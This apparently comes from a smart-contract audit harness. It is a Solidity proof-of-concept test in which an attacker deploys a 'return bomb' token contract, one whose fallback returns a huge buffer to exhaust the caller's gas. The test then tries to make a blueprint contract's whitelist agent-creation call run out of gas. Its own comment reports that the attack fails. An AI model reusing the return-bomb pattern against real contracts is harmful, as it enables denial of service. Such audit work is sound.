// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract ReturnBombToken_9110_L07_r1 {
    fallback() external {
        assembly {
            return(0, 1000000)
        }
    }
}

contract Exploit_9110_L07_r1 is ExhibitHarness {
    function _setupWhitelist(address user, uint256 tokenId) private {
        MockERC721 nft = new MockERC721();
        nft.mint(user, tokenId);
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addWhitelistAddress(user);
    }

    function _deployBomb(address attacker) private returns (address) {
        vm.prank(attacker);
        ReturnBombToken_9110_L07_r1 bomb = new ReturnBombToken_9110_L07_r1();
        blueprint.addPaymentAddress(address(bomb));
        blueprint.setCreateAgentTokenCost(address(bomb), 100e18);
        return address(bomb);
    }

    function _tryWhitelistCreate(address user, bytes32 pid, uint256 tokenId)
        private
        returns (bool ok)
    {
        vm.prank(user);
        try blueprint.createAgentWithWhitelistUsers(
            pid,
            "proposal",
            address(0),
            "https://example.com",
            tokenId
        ) returns (bytes32) {
            ok = true;
        } catch {
            ok = false;
        }
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address attacker = address(0xA77);
        address victim = address(0xB0B);
        _attacker(attacker);
        _victim(victim);

        _setupWhitelist(victim, 1);
        _deployBomb(attacker);

        bytes32 pid = keccak256("whitelist-return-bomb-test");
        bool ok = _tryWhitelistCreate(victim, pid, 1);

        // Claimed harmful outcome: the whitelist path should OOG because the
        // attacker-controlled payment token is used. It is not: tokenAddress is
        // hardcoded to address(0), so the call succeeds and this assertion fails.
        assertFalse(ok, "whitelist path did not OOG; payment token is not attacker-influenced");
    }
}
